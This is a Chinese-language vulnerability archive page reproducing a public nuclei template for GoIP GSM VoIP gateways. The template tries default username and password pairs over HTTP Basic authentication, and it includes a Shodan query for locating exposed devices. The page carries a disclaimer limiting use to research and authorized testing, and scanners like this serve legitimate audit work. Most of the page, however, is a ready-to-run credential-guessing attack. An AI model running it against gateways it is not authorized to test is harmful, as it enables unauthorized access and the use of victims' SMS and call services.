---
title: 'goip-default-login: GoIP GSM VoIP Gateway - Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: GoIP GSM VoIP Gateway
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/goip-default-login.yaml
biupoc_url: https://poc.biu.life/ti/me12_iqoMOmOzzmM49Pk0zZb1mHhReFChZ-JYYEh__1lXR2bdaJmYSbLYsCyVm4QWt1v5y6M8hwp_3jrKohAN9AWtkuj2bTw-uaomQ
references:
- https://gist.github.com/killvxk/c9abc5fbf228d0c3866b51b06a2665c0
- https://gist.github.com/emadshanab/9e2c4e06875c5c06412f2d6d11cd4669
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/goip-default-login.yaml
- https://www.discoverytelecom.eu/upload/iblock/e87/voip2gsm.pdf
- https://storage.ua.prom.st/232233_usermanualgoipseries.pdf
- http://www.hybertone.com/uploadfile/download/20140304125509964.pdf
- https://sksmsgateway.com/wp-content/uploads/2022/08/SKYLINE-SK-Gateway-User-Manual.pdf
- https://goip-pro.ru/files/pdf/manual_gsm-voip-gateway_goip32_x4_4g.pdf
- https://s4e.io/tools/goip-gsm-voip-gateway-default-login-scanner
- https://sysnetcenter.com/documents/gsm-gateway-goip-usermanual.pdf
---

# goip-default-login: GoIP GSM VoIP Gateway - Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/me12_iqoMOmOzzmM49Pk0zZb1mHhReFChZ-JYYEh__1lXR2bdaJmYSbLYsCyVm4QWt1v5y6M8hwp_3jrKohAN9AWtkuj2bTw-uaomQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：GoIP GSM VoIP Gateway
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

GoIP GSM VoIP Gateway Default Password, Allows attackers to send, receive sms and calls.

## PoC

```yaml
id: goip-default-login

info:
  name: GoIP GSM VoIP Gateway - Default Password
  author: drfabiocastro
  severity: high
  description: |
    GoIP GSM VoIP Gateway Default Password, Allows attackers to send, receive sms and calls.
  reference:
    - http://en.dbltek.com/
    - https://medium.com/@hackatnow/how-to-create-a-python-script-to-find-goip-gsm-gateway-on-shodan-and-send-sms-ussd-via-goip-e2e203f5d339
    - https://www.voip-systems.ru/assets/files/voip/voip-gsm/User_Manual_1_4_8_16.pdf
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 12
    shodan-query: 'HTTP/1.0 401 Please Authenticate\r\nWWW-Authenticate: Basic realm="Please Login"'
  tags: default-login,goip,gsm,vuln

http:
  - raw:
      - |
        GET /default/en_US/status.html HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    attack: clusterbomb
    payloads:
      username:
        - admin
        - root
        - sms
        - user
      password:
        - admin
        - root
        - 1234
    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Status"
          - "GoIP"
          - "Summary"
          - "Logout"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022074037455479f69b573c31b8d5a5ebec7cf47583f21d4c85c0776ee49a94c74a8022100a634ba39b743499c36382902ef1c3f60fe18298be23e5b7bc37ce77cc0b43cb6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_goip-default-login-goip-gsm-voip-gateway-default-password.yaml`](../../pocs/2025/2025_goip-default-login-goip-gsm-voip-gateway-default-password.yaml)


## 参考链接

- https://gist.github.com/killvxk/c9abc5fbf228d0c3866b51b06a2665c0
- https://gist.github.com/emadshanab/9e2c4e06875c5c06412f2d6d11cd4669
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/goip-default-login.yaml
- https://www.discoverytelecom.eu/upload/iblock/e87/voip2gsm.pdf
- https://storage.ua.prom.st/232233_usermanualgoipseries.pdf
- http://www.hybertone.com/uploadfile/download/20140304125509964.pdf
- https://sksmsgateway.com/wp-content/uploads/2022/08/SKYLINE-SK-Gateway-User-Manual.pdf
- https://goip-pro.ru/files/pdf/manual_gsm-voip-gateway_goip32_x4_4g.pdf
- https://s4e.io/tools/goip-gsm-voip-gateway-default-login-scanner
- https://sysnetcenter.com/documents/gsm-gateway-goip-usermanual.pdf
